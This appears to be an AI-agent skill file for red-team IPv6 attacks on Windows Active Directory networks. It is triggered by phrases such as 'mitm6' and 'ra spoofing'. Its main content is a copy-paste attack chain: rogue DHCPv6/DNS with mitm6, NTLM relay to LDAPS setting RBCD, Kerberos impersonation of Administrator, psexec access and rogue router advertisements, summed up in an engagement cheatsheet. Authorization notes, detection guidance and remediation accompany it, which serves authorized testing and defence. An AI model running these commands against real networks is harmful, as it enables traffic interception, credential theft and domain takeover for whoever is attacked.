---
name: godmode-ipv6-attacks
description: "IPv6 attacks against dual-stack Windows/Active Directory networks for authorized red-team engagements: mitm6 rogue DHCPv6 + rogue DNS to become clients' primary DNS server, Router Advertisement (RA) spoofing and SLAAC-based address injection, WPAD delivery over IPv6, and relaying captured IPv6/NTLM authentication to LDAP/LDAPS for RBCD, Shadow Credentials, or directory dump. Covers why IPv6 is the frequent blind spot (DHCP snooping/DAI/RA Guard rarely deployed), dual-stack pivoting, and the mitm6+ntlmrelayx chain to domain compromise. Load when a Windows LAN is dual-stack or IPv6-enabled-by-default and IPv4 L2 defenses are hardened, or when LLMNR poisoning is too quiet/ineffective."
version: "1.1.0"
last_verified: "2026-12-25"
category: network
surface: "Dual-stack IPv6 Windows/AD network"
severity: critical
difficulty: advanced
triggers:
  - "ipv6 attack"
  - "mitm6"
  - "dhcpv6 spoofing"
  - "rogue dhcpv6"
  - "router advertisement spoofing"
  - "ra spoofing"
  - "slaac attack"
  - "ipv6 dns takeover"
  - "ipv6 ntlm relay"
  - "dual stack pivot"
tags:
  - network
  - ipv6
  - mitm
  - active-directory
  - relay
mitre:
  - T1557
  - T1557.003
  - T1557.001
  - T1187
  - T1040
cwe:
  - CWE-300
  - CWE-290
  - CWE-294
capec:
  - CAPEC-94
  - CAPEC-142
tools:
  - mitm6
  - impacket-ntlmrelayx
  - scapy
  - thc-ipv6
  - responder
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-relay-poisoning
  - godmode-network-attacks
authorization: required
sources:
  - title: "Fox-IT — mitm6: compromising IPv4 networks via IPv6"
    url: "https://blog.fox-it.com/2018/01/11/mitm6-compromising-ipv4-networks-via-ipv6/"
    date: "2018-01"
    kind: research
  - title: "fox-it/mitm6"
    url: "https://github.com/fox-it/mitm6"
    kind: tool
  - title: "dirkjanm/mitm6 (fork + docs)"
    url: "https://github.com/dirkjanm/mitm6"
    kind: tool
  - title: "The Hacker Recipes — mitm6 / IPv6 DNS takeover"
    url: "https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications/dhcpv6-spoofing"
    kind: research
  - title: "Impacket — ntlmrelayx"
    url: "https://github.com/fortra/impacket"
    kind: tool
  - title: "THC-IPV6 toolkit"
    url: "https://github.com/vanhauser-thc/thc-ipv6"
    kind: tool
  - title: "MITRE ATT&CK — DHCP Spoofing (T1557.003)"
    url: "https://attack.mitre.org/techniques/T1557/003/"
    kind: standard
  - title: "Synacktiv — NTLM reflection is dead, long live NTLM reflection (CVE-2025-33073)"
    url: "https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025"
    date: "2025-06"
    kind: research
  - title: "dirkjanm — NTLM relaying to AD CS (ESC8)"
    url: "https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/"
    date: "2021-06"
    kind: research
---

# IPv6 Attacks — Compromising Dual-Stack Windows Networks

Almost every modern Windows host prefers IPv6 and has it enabled by default, yet most networks only *defend* IPv4: they run DHCP snooping, Dynamic ARP Inspection, and port security on v4, while IPv6 has no DHCPv6 server at all and no RA Guard / DHCPv6 Guard on the switches. That gap is the opening. Because Windows clients continuously ask for IPv6 configuration (DHCPv6) and prefer v6 for name resolution, an attacker who answers those requests becomes the client's **DNS server** — and from "I am your DNS" it's a short, reliable walk to capturing authentication and relaying it to LDAP for domain escalation. On a hardened IPv4 segment where LLMNR poisoning is quiet, `mitm6` is usually the single most reliable primary-access technique.

> **Authorization:** `mitm6` reconfigures clients' DNS and can disrupt connectivity if left running; the relay step can modify AD objects (RBCD, Shadow Credentials). Stay within written scope, time-box the rogue server, agree which escalation is permitted, and revert any directory changes. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Confirm dual-stack:** are clients IPv6-enabled and is there *no* legitimate DHCPv6 server? (Usually yes.)
2. **Start the relay listener** (ntlmrelayx) aimed at LDAP/LDAPS on a DC, in `--delegate-access` / shadow-credentials mode.
3. **Start `mitm6`** to answer DHCPv6 and become clients' DNS; serve a WPAD entry so browsers/OS fetch a proxy config and authenticate.
4. **Harvest + relay** the IPv6/NTLM authentication to LDAP → set RBCD or Shadow Credentials on a target computer/user, or dump the directory (LAPS/gMSA).
5. **Escalate** using the delegation primitive (request a service ticket as any user → local admin on the target).
6. **Prove impact safely**, stop `mitm6`, and revert directory changes.

---

## Reconnaissance & Surface Mapping

```bash
# Is IPv6 live and is anyone answering DHCPv6/RA legitimately? (you want: nobody)
sudo tcpdump -i eth0 -nn 'icmp6 or (udp and port 547) or (udp and port 546)'
#   RA (ICMPv6 type 134), RS (133), DHCPv6 Solicit (UDP 547 from client ::546)
# Enumerate IPv6-speaking hosts via all-nodes multicast
ping6 -c 3 ff02::1%eth0
# THC-IPV6 recon
sudo atk6-dump_router6 eth0          # existing routers/RAs
sudo atk6-alive6 eth0                # live IPv6 hosts
```

Decision tree:
- **No legitimate DHCPv6 + clients IPv6-on** → `mitm6` will win; proceed.
- **RA Guard / DHCPv6 Guard present** → your rogue RAs/offers get dropped at the switch; fall back to IPv4 techniques (`godmode-network-attacks`, `godmode-relay-poisoning`).
- **LDAP signing + channel binding enforced on DC** → relay to LDAP fails; still useful for directory *read* in some cases, else pivot to AD CS/ESC8 via `godmode-relay-poisoning`.

---

## Detection & Triage

A quick way to validate exploitability without full compromise: run `mitm6` briefly and confirm a client accepts your DNS (its `ipconfig` shows a link-local DNS = your fe80 address). That alone demonstrates the misconfiguration for the report.

---

## Exploitation

### mitm6 — rogue DHCPv6 + rogue DNS (the core technique)

Windows clients periodically send DHCPv6 Solicits for IPv6 configuration. `mitm6` replies, assigning the client an IPv6 address and — crucially — setting *itself* as the client's DNS server. Now every name the client can't resolve over v4 it asks *you*; you answer with your address, and when it connects + authenticates (helped by a served WPAD), you relay it.

```bash
# 1. Start the relay FIRST so it's listening when auth arrives
ntlmrelayx.py -6 -t ldaps://dc01.corp.local -wh wpad.corp.local --delegate-access
#   -6            : IPv6 mode
#   -wh <host>    : serve a WPAD file for this (fake) host to coax proxy auth
#   --delegate-access : configure RBCD on a computer object we relay
# 2. Start mitm6 to become DHCPv6 + DNS for the domain's clients
sudo mitm6 -d corp.local
#   -d <domain> : only spoof DNS for this domain (scoping = less disruption)
#   add -i eth0, --ignore-nofqdn, and -hw/-hb host allow/deny lists to stay surgical
```

What happens next: a client renews IPv6, gets you as DNS, asks you for `wpad.corp.local`, fetches your WPAD, and authenticates through the rogue proxy — that NTLM auth is relayed to LDAPS, where `--delegate-access` writes `msDS-AllowedToActOnBehalfOfOtherIdentity` (RBCD) so the relayed computer account can be impersonated.

### RA spoofing / SLAAC

Instead of (or alongside) DHCPv6, you can send rogue Router Advertisements so clients auto-configure (SLAAC) using your prefix/route and treat you as the default router — a broader on-path position.

```bash
# THC-IPV6: flood rogue RAs (DISRUPTIVE — can degrade the segment; use sparingly/targeted)
sudo atk6-fake_router6 eth0 2001:db8:dead:beef::/64
# RDNSS option to push yourself as DNS via RA (where clients honor RFC 8106)
sudo atk6-fake_router26 -D <client_mac> eth0
```

RA spoofing is noisier than `mitm6`'s DHCPv6 approach and more likely to cause outages — prefer `mitm6` for stealth; use RA when DHCPv6 is filtered but RA Guard is absent.

### Dual-stack pivoting

Once you are a client's DNS/router, you control name resolution for both stacks' fallbacks. Redirect an internal hostname to your capture host, serve WPAD for credential capture, or MITM an internal service that resolves via you. Combine with IPv4 ARP MITM (`godmode-network-attacks`) for hosts that prefer v4 for a given flow.

### Relay outcomes (what you get at the DC)

- **`--delegate-access` (RBCD):** impersonate any user to the relayed computer → local admin on that host.
```bash
# after RBCD is set on TARGET$ via a controlled computer account ATTACKER$:
getST.py -spn cifs/target.corp.local -impersonate Administrator 'corp.local/ATTACKER$:password'
export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass target.corp.local      # local admin (gate exec)
```
- **`--shadow-credentials`:** add a key credential to a victim object, then PKINIT as it.
- **Directory dump:** `--dump-laps`, `--dump-gmsa`, `--dump-adcs` for read-only intel (safer PoC).

---

## Command Arsenal

The commands above cover the common chain. The **full, copy-paste arsenal** — recon (tcpdump/THC-IPV6/alive6), scoped `mitm6` flag matrix, the complete `ntlmrelayx -6` target matrix (LDAPS→RBCD/Shadow Creds, LDAP read-only dumps, ADCS/ESC8, SMB), RBCD/Shadow-Cred/ESC8 escalation, RA/SLAAC/NA/redirect6 via THC-IPV6, and full teardown/revert — is in [`arsenal.md`](arsenal.md). Load it when you need the exhaustive set for a specific phase.

## Bypass Playbook / OPSEC

The evasion game here is **answering client config quietly and staying inside what the switch (RA Guard/DHCPv6 Guard) and DC (LDAP signing/EPA, SMB signing) will accept**, then reverting cleanly. The full playbook — the primary-access gating table (DHCPv6/RA Guard), the relay-payoff gating table (LDAP 389 signing vs 636 channel binding, SMB signing, ESC8 vs ESC11, ADCS HTTPS+EPA), the quiet→loud ordering, and the "it yielded nothing is a finding" framing — is in [`bypasses.md`](bypasses.md).

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **mitm6 → LDAP(S) relay → RBCD / Shadow Credentials** | Dual-stack AD without LDAP signing+EPA | Highest-reliability primary-access + escalation on hardened-IPv4 nets (Fox-IT; dirkjanm) |
| ongoing | **DHCPv6 blind spot** — IPv4 DHCP snooping/DAI don't cover v6 | Most enterprises | RA Guard / DHCPv6 Guard rarely enabled; this is the root cause (The Hacker Recipes) |
| 2025-06 | **CVE-2025-33073** — SMB client NTLM (and Kerberos) **reflection**: coerce a victim to authenticate to a crafted/marshalled name (`CredMarshalTargetInfo`) that reflects the auth back to the victim's own SMB → **SYSTEM** on any host not enforcing SMB signing. Patched 2025-06-10 (Patch Tuesday); CISA KEV; PoC bypasses of the narrow client-side fix reported | Windows hosts without **SMB signing required** | Pairs with v6/coercion to reach a self-relay; the only robust fix is SMB signing — verify UBR vs MSRC table. (Synacktiv analysis) |
| ongoing | **Relay to AD CS ESC8 (HTTP) / ESC11 (ICPR-RPC)** as the LDAP-blocked fallback | AD CS web/RPC enrollment without EPA/encryption | When LDAP signing+EPA kill the LDAP relay, pivot the mitm6-captured auth to ADCS (`godmode-relay-poisoning`) |
| ongoing | **WebClient/WebDAV coercion over v6** — quieter trigger than Spooler; HTTP auth is relayable even where SMB signing is on | Hosts with WebClient service running | Enumerate with `nxc -M webdav`; `-wh`/WPAD coaxes the callback |
| ongoing | **WPAD-over-IPv6 credential capture** survives MS16-077 | Windows clients | DNS-based WPAD delivery via rogue v6 DNS still coaxes NTLM (Fox-IT) |
| mitigation-trend | **LDAP channel binding enforced by default** on newer DCs | Recent Windows Server | When enforced, LDAPS relay fails — verify per DC build; pivot to AD CS/ESC8 |

Verify any CVE claim against the vendor advisory before citing a number; the IPv6 primitives themselves are misconfiguration-driven rather than tied to a single CVE.

---

## Proving Impact (Safe PoC)

- Scope `mitm6` tightly (`-d corp.local`, host allow-list) and run it briefly — enough to show one client accepting rogue DNS.
- Prefer a **read-only relay** (`--dump-laps`/`--dump-gmsa` on a lab OU) or demonstrate RBCD was *writable* and then **revert the attribute** rather than fully impersonating a DA.
- Record the `msDS-AllowedToActOnBehalfOfOtherIdentity` / `msDS-KeyCredentialLink` you wrote and remove it in teardown.
- Screenshot: client `ipconfig` showing your DNS, the relayed LDAP write, and the resulting ticket — with timestamps.

---

## Detection / Defender View

- **Rogue DHCPv6:** DHCPv6 Advertise/Reply (UDP 547) from a non-infrastructure host; clients suddenly using a link-local DNS server. Fox-IT published Snort/Suricata signatures for rogue DHCPv6 and WPAD-over-IPv6.
- **RA spoofing:** unexpected Router Advertisements (ICMPv6 134) from new MACs; new default routers/prefixes on clients.
- **Relay:** machine accounts binding to LDAP from unusual hosts; writes to `msDS-AllowedToActOnBehalfOfOtherIdentity` / `msDS-KeyCredentialLink`; Event ID 5136 (directory object modified).
- **Hunt:** inventory IPv6 enablement vs. RA Guard/DHCPv6 Guard coverage; alert on any DHCPv6 server not on the allow-list; monitor for new RBCD/Shadow-Cred attributes domain-wide.

## Remediation

- **Deploy RA Guard and DHCPv6 Guard** on access switches — drops rogue RAs/offers at L2 (the real fix).
- **Disable IPv6 only if genuinely unused** (Microsoft discourages blanket disabling; prefer filtering). If unused, block DHCPv6 (UDP 546/547) and ICMPv6 RA from untrusted ports.
- **Enforce LDAP signing *and* LDAP channel binding (EPA)** on DCs — kills the LDAP(S) relay payoff.
- **Disable WPAD** (GPO + hosts entry) so rogue DNS can't deliver a proxy config.
- **Require SMB signing**, migrate off NTLM, and apply tiered admin to limit relay blast radius.
- Monitor for and alert on unauthorized DHCPv6/RA sources.

## Engagement Cheatsheet

```bash
# 1. confirm dual-stack, no legit DHCPv6
sudo tcpdump -i eth0 -nn 'udp port 547 or icmp6'
# 2. listener first (IPv6 relay to LDAPS, set RBCD)
ntlmrelayx.py -6 -t ldaps://dc01.corp.local -wh wpad.corp.local --delegate-access
# 3. become DHCPv6 + DNS (scoped to the domain)
sudo mitm6 -d corp.local
# 4. escalate via RBCD once set
getST.py -spn cifs/target.corp.local -impersonate Administrator 'corp.local/ATTACKER$:pw'
# 5. stop mitm6, revert RBCD/shadow-cred attributes, write up RA Guard + LDAP EPA
```

## Pitfalls & OPSEC

- `mitm6` left running disrupts IPv6 for the segment — scope with `-d` and host lists, and time-box it.
- RA spoofing is far noisier and more outage-prone than DHCPv6 — prefer `mitm6` unless DHCPv6 is filtered.
- If LDAP channel binding is enforced, the relay to LDAPS fails silently — fall back to AD CS/ESC8 via `godmode-relay-poisoning`.
- Relay requires a *victim authentication* — you still depend on clients renewing/needing name resolution; be patient or trigger activity ethically within scope.
- RBCD/Shadow-Cred writes are persistent backdoors if forgotten — always revert.
- Don't blanket-disable IPv6 as a "fix" in the report; recommend RA Guard/DHCPv6 Guard + LDAP EPA, which Microsoft supports.

## Key References

- MITRE ATT&CK T1557 / T1557.003 (DHCP spoofing), T1557.001, T1187; CWE-300/290/294; CAPEC-94/142.
- Fox-IT — mitm6: compromising IPv4 networks via IPv6 — https://blog.fox-it.com/2018/01/11/mitm6-compromising-ipv4-networks-via-ipv6/
- fox-it/mitm6 — https://github.com/fox-it/mitm6 ; dirkjanm/mitm6 — https://github.com/dirkjanm/mitm6
- The Hacker Recipes — DHCPv6 spoofing — https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications/dhcpv6-spoofing
- Impacket (ntlmrelayx) — https://github.com/fortra/impacket ; THC-IPV6 — https://github.com/vanhauser-thc/thc-ipv6
- Synacktiv — CVE-2025-33073 NTLM/Kerberos SMB reflection analysis — https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025
- dirkjanm — NTLM relaying to AD CS (ESC8) — https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/
- Companion files: [`arsenal.md`](arsenal.md) (full command set), [`bypasses.md`](bypasses.md) (OPSEC / defense-gating).
